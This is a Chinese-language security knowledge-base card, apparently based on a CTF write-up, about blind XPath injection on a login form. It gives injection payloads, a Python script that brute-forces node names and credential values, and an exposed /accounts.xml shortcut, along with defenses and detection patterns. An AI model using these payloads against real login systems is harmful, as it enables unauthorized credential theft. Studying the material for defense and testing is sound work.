---
id: web-generic-xpath-login-blind-parent-name-positional-child-oracle
title: 登录口 XPath 盲注：SQL 式 payload 不通、命中时回显 ???；用 substring(name(parent::*[position()=1]),pos,1) 逐字符枚举父节点名，再用 //user[1]/*[2] 与 /text() 取子节点名与值
type: scenario
domain: web
path: web/generic/xpath
technique: xpath-login-blind-parent-name-positional-child-oracle
tags:
- xpath
- injection
- blind
- boolean-based
- login
- php
- xml
- web
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1449
  verified_at: '2026-12-21T02:04:25+08:00'
  notes: 已对照原文、截图与枚举脚本核对：登录口 ???（3 字节）命中 oracle、substring(name(parent::*[position()=1]),pos,1) 枚举父节点 user、//user[1]/*[2] 与 /text() 取子节点名值、Burp Intruder 长度 279 vs 2059 差分、Python 逐位脚本及 /accounts.xml 非预期泄露均与原文一致；卡内管理员凭据与 flag 均未写入；原文未给组件版本，未设 affected_versions；dedup 除自身外同 sink 候选 web-generic-xpath-blind-boolean-extraction（通用布尔提取 0.8899）触发条件与过程不同，--force 与 dedup_review 成立；未本地复测。
url: /docs/web/generic/xpath/web-generic-xpath-login-blind-parent-name-positional-child-oracle/
draft: false
kb_aliases:
- XPath 盲注 登录
- name(parent::*) 枚举节点名
- substring name parent xpath
- ??? 回显 XPath
- //user[1]/*[2] 盲注
- XPath 盲注 节点结构枚举
- accounts.xml 用户库泄露
---

## 一句话结论

登录口把用户名直接拼进 XPath 谓词时：SQL 注入式的 `guest' or 1 or'` 走不通，但响应里偶尔出现的 `???`（3 字节短页）就是 XPath 谓词命中时的布尔 oracle；用 `'or substring(name(parent::*[position()=1]),pos,1)='c` 逐字符枚举出父节点名 `user`，再用 `//user[1]/*[2]`、`//user[1]/*[2]/text()` 枚举子节点名与值，即可拿到管理员用户名/口令并登录（另有非预期解：`/accounts.xml` 用户库直接暴露在 Web 根目录）。

## 原理

- 查询形如 `//user[uS3rNaM3/text()='<username>' and PaSSW0rd/text()='<password>']`（XPath 1.0），用户名被直接拼进谓词；登录失败分「Invalid username / Wrong password」两种回显。
- 单引号 SQL 语法（`guest' and 1 or '` 之类）在 XPath 引擎里不是合法表达式或命中语义不同 → 布尔注入「怎么尝试都无果」；但 `' or <条件> or '` 能把谓词变成可求值的布尔表达式：`<条件>` 为 true 时 XPath 返回节点、应用走另一分支，页面输出变成 `???`（3 字节，比正常登录页 2059 字节短）；为 false 时仍是普通失败页。于是得到布尔 oracle：命中 = `???`。
- 不知道 XML 结构时的枚举：
  - 父节点名：`substring(name(parent::*[position()=1]),i,1)='c'`——`parent::*[position()=1]` 取谓词上下文的父节点，`name()` 取节点名，`substring` 取第 i 个字符；
  - 子节点名/值：`substring(//user[1]/*[2],i,1)='c'` 或 `name(//user[1]/*[2])`（`//user[1]/*[2]` 取第一个 user 的第 2 个子节点），取值用 `//user[1]/*[2]/text()`；
  - 多个 user 节点用 `//user[j]` 递增。
- 原文用 Burp Intruder 对父节点名第 1 个字符爆破候选字母，发现 `'u'` 时响应长度 279（`???`）而非 2059；再用 Python 脚本按 `string.printable` 逐位爆出 `user`，接着爆出子节点值与管理员用户名/口令。
- **非预期解**：XML 用户库 `accounts.xml` 放在 Web 根目录，直接 GET 即得全部 `<user><uS3rNaM3>…</uS3rNaM3><PaSSW0rd>…</PaSSW0rd><type>…</type></user>`（含管理员），无需注入。

## 触发条件

- 登录（或其它查询）把用户输入拼进 XPath，未转义/未用变量绑定；
- 命中与未命中在响应上有差异（原文是 3 字节 `???` vs 正常登录页）；
- 可注入 `' or … or '` 形式的布尔表达式（或能闭合引号）；
- 服务端 XPath 1.0 支持 `substring`/`name`/`parent::*` 等函数与轴（libxml2 等）。

## 利用步骤

1. 登录页先试源码注释/弱口令里的普通账号（如 guest），看有无其它功能；观察用户名/密码错误是否分开回显。
2. 用 `'or 1 or'`、`'and 0 or'` 之类探响应差异；注意到谓词命中时出现 `???`（3 字节）的异常响应，把它当布尔 oracle。
3. 爆父节点名：`'or substring(name(parent::*[position()=1]),i,1)='c`（Burp Intruder / 脚本逐位）。
4. 爆出 `user` 后，用 `//user[j]/*[k]`、`name(//user[j]/*[k])`、`//user[j]/*[k]/text()` 逐节点取值，拿到管理员 username / password。
5. 用管理员登录 → flag。
6. 顺手试 `/accounts.xml` 等 XML 存储文件是否在 Web 目录（原文直接泄露整库）。

## PoC

```text
# 登录表单 POST：username=<payload>&password=1
' or substring(name(parent::*[position()=1]),1,1)='u
' or substring(//user[1]/*[2],1,1)='u' or 'a'='a
' or substring(//user[1]/*[2]/text(),1,1)='a' or 'a'='a
```

```python
import requests, string
url = "http://<target>/"
payload = "'or substring(name(parent::*[position()=1]),%s,1)='%s'"
res = ""
for i in range(1, 1000):
    for j in string.printable:
        r = requests.post(url, data={"username": payload % (i, j), "password": "1"})
        if "Invalid" not in r.content[1470:1490]:   # 命中时页面变成 ???（长度 279）
            res += j
            print(res)
            break
```

```text
# 非预期：直接获取 XML 用户库
GET /accounts.xml HTTP/1.1
Host: <target>
```

## 变体与关联

- 基础 XPath 布尔盲注（string-length/substring、长度二分）：[[web-generic-xpath-blind-boolean-extraction]]；认证绕过（`' or '1'='1` 恒真）：[[web-generic-xpath-auth-bypass]]。
- 结构未知时的枚举函数/轴：`name()`、`local-name()`、`parent::*[position()=1]`、`//user[i]/*[j]`、`text()`；`substring(节点, i, 1)` 对无子元素的节点直接取其字符串值。
- 非预期：XML 用户库/数据库文件（`accounts.xml` 等）落在 Web 根目录 → 直接下载泄露（原文同题）。
- 边界：libxml2 的 XPath 1.0 无 sleep，不能时间盲注；若查询用 XPath 变量绑定（`$u`）则无注入；命中/未命中响应无差异时需换侧信道。
- 关联：同注入点上的 SQL 注入思路参考 [[web-generic-sqli-mysql-false-injection-implicit-cast-constant-true]] 等布尔盲注卡。

## 检测与防御

- 不拼接 XPath：用 XPath 变量绑定（DOMXPath::evaluate 传 $params）或改走参数化数据库查询；
- 登录失败统一响应（不区分用户名/密码，也不因谓词命中改变页面）；限速/验证码；
- 不要把 XML 数据库/用户文件放在 Web 根目录；限制 `.xml` 访问；
- 检测：参数中出现 `substring(`、`name(`、`parent::`、`//user[`、`or '` 等片段与高频枚举请求。
